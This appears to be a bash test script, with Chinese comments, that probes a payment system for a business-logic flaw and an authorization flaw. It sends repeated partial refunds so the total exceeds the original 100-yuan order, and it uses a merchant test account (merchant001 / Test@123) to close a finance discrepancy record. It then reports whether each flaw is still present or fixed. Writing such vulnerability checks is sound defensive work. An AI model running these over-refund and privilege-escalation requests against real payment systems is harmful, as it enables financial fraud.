#!/usr/bin/env bash
# V6 对账 / 退款越权（CWE-840）
# 攻击思路一：同一笔 100 元订单连退 3 次，每次 50 元，累计退 150 元。
# 攻击思路二：用非 FINANCE 角色调用差错单关闭接口。
# 判据：vuln 超退成功、差错单 200；fixed 409 + 403。
set -u
cd "$(dirname "$0")" || exit 1
. ./lib.sh

echo "== V6 退款越权 / 超退 =="
hr
login >/dev/null
CARD=$(ensure_card)
echo "卡号       : $CARD"
ensure_balance "$CARD" 20000

# 造一笔 100.00 元的已支付订单
code=$(curl -s "$BASE/api/cards/$CARD/pay-code" -H "Authorization: Bearer $TOKEN" | json_get payCode)
ONO="V6$(date +%s)$RANDOM"
SIGN=$(sign_header_terminal 1 T0001 "$ONO" 10000 1)
ORDER=$(curl -s -X POST "$BASE/api/merchant/pay/main-scan" \
  -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
  -H "X-Term-Sign: $SIGN" \
  -d "{\"payCode\":\"$code\",\"amountCent\":10000,\"terminalNo\":\"T0001\",\"orderNo\":\"$ONO\"}" | json_get orderNo)
echo "原订单     : $ORDER（100.00 元）"

BEFORE=$(balance_of "$CARD")
echo "退款前余额 : $(yuan "$BEFORE") 元"
hr

TOTAL=0
for i in 1 2 3; do
  R=$(curl -s -X POST "$BASE/api/refunds" \
    -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
    -d "{\"orderNo\":\"$ORDER\",\"amountCent\":5000,\"reason\":\"第 $i 次退款\"}")
  if echo "$R" | grep -q '"refundNo"'; then
    TOTAL=$((TOTAL + 5000))
    echo "  第 $i 次退 50.00 元 → 成功，累计已退 $(yuan "$TOTAL") 元"
  else
    echo "  第 $i 次退 50.00 元 → 拒绝：$(echo "$R" | head -c 140)"
  fi
done

AFTER=$(balance_of "$CARD")
hr
echo "退款前余额 : $(yuan "$BEFORE") 元"
echo "退款后余额 : $(yuan "$AFTER") 元"
echo "累计退款   : $(yuan "$TOTAL") 元（原单 100.00 元）"
if [ "$TOTAL" -gt 10000 ]; then
  echo ">>> 结论：漏洞存在。累计退款超过原单，多退 $(yuan $((TOTAL - 10000))) 元。"
else
  echo ">>> 结论：已修复。累计退款额被限制在原单金额内。"
fi

hr
echo "== V6 差错单关闭越权（用商户账号）=="
DIFF_ID="${DIFF_ID:-1}"
echo "  目标差错单 : #$DIFF_ID"
if login merchant001 Test@123 >/dev/null 2>&1; then
  echo "  当前身份   : merchant001（MERCHANT，本不应有对账权限）"
  R=$(curl -s -X POST "$BASE/api/finance/recon/diffs/$DIFF_ID/close" \
    -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" \
    -d '{"handleType":"CLOSE","remark":"商户越权关闭"}')
  echo "  关闭结果   : $R"
  if echo "$R" | grep -q '"status":"CLOSED"'; then
    echo "  >>> vuln：商户成功关闭财务差错单（越权）。"
  elif echo "$R" | grep -q '403\|无权\|Access Denied'; then
    echo "  >>> fixed：角色校验生效，商户被拒绝。"
  else
    echo "  >>> 其他结果，检查差错单 $DIFF_ID 是否存在（可先跑一次对账导入）。"
  fi
else
  echo "  商户账号登录失败，跳过此项。"
fi